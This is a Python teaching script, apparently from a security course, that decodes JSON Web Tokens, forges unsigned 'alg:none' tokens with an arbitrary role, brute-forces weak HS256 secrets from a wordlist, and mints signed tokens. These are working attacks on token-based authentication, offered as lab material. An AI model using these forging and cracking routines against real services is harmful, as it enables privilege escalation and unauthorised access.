#!/usr/bin/env python3
"""BSCS3114 Chapter 7 - a tiny JWT toolbox (HS256) to see how tokens break and hold.

Usage:
  python3 jwt_tool.py decode     <token.jwt>                  # show header + payload (NOT secret!)
  python3 jwt_tool.py forge-none <role>                       # forge a token with alg:none (no signature)
  python3 jwt_tool.py crack      <token.jwt> <wordlist>       # brute-force a weak HS256 secret
  python3 jwt_tool.py forge      <secret> <role> [exp_hours]  # mint a valid HS256 token

A JWT is  base64url(header).base64url(payload).base64url(signature)  - the first
two parts are only *encoded*, never encrypted. Security comes from the signature,
so a server MUST verify it (and reject alg:none). See gate.py for the two sides.
"""
import sys, json, hmac, hashlib, base64, time


def b64url(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def b64url_dec(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def sign_hs256(signing_input: bytes, secret: str) -> str:
    return b64url(hmac.new(secret.encode(), signing_input, hashlib.sha256).digest())


def make(header: dict, payload: dict, secret: str | None) -> str:
    si = (b64url(json.dumps(header, separators=(",", ":")).encode()) + "." +
          b64url(json.dumps(payload, separators=(",", ":")).encode()))
    sig = "" if secret is None else sign_hs256(si.encode(), secret)
    return si + "." + sig


def decode(path):
    tok = open(path).read().strip()
    h, p, s = tok.split(".")
    print("header :", json.loads(b64url_dec(h)))
    print("payload:", json.loads(b64url_dec(p)))
    print("sig    :", (s[:24] + "...") if s else "(none - alg:none, UNSIGNED)")


def forge_none(role):
    # alg:none means "trust me, no signature" - a server that does not check will accept it
    tok = make({"alg": "none", "typ": "JWT"},
               {"sub": "northstar", "role": role, "iat": int(time.time())}, None)
    print(tok)


def crack(path, wordlist):
    tok = open(path).read().strip()
    si, sig = tok.rsplit(".", 1)
    with open(wordlist, "r", encoding="latin-1") as f:
        for i, line in enumerate(f, 1):
            cand = line.rstrip("\n")
            if sign_hs256(si.encode(), cand) == sig:
                print(f"[+] secret found after {i} tries: {cand}")
                return
            if i % 200000 == 0:
                print(f"    ...tried {i} candidates", file=sys.stderr)
    print("[-] secret not in this wordlist")
    sys.exit(1)


def forge(secret, role, exp_hours="1"):
    now = int(time.time())
    tok = make({"alg": "HS256", "typ": "JWT"},
               {"sub": "northstar", "role": role, "iat": now,
                "exp": now + int(float(exp_hours) * 3600)}, secret)
    print(tok)


def main():
    a = sys.argv[1:]
    if not a:
        print(__doc__); sys.exit(2)
    try:
        {"decode": decode, "forge-none": forge_none,
         "crack": crack, "forge": forge}[a[0]](*a[1:])
    except (KeyError, TypeError):
        print(__doc__); sys.exit(2)


if __name__ == "__main__":
    main()
